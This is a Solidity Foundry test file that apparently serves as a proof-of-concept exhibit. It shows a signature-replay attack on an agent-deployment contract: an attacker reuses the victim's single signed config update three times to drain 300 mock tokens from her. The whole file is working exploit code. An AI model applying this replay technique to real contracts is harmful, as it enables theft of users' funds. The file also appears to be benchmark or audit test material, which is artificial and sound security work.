// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L01_r1 is ExhibitHarness {
    uint256 private constant UPDATE_COST = 100 ether;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _createAgent(address alice, bytes32 pid) private returns (bytes32 requestID) {
        mockToken.mint(alice, 1000 ether);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(alice);
        requestID = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );
    }

    function _signConfig(bytes32 pid, string memory config) private returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);

        _setupPayment();
        bytes32 pid = bytes32(uint256(1));
        bytes32 requestID = _createAgent(alice, pid);

        string memory config = "config-v1";
        bytes memory sig = _signConfig(pid, config);

        uint256 beforeBal = mockToken.balanceOf(alice);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        vm.startPrank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, config, sig);
        vm.stopPrank();

        assertEq(
            mockToken.balanceOf(alice),
            beforeBal - UPDATE_COST * 3,
            "replay did not drain victim"
        );
    }
}
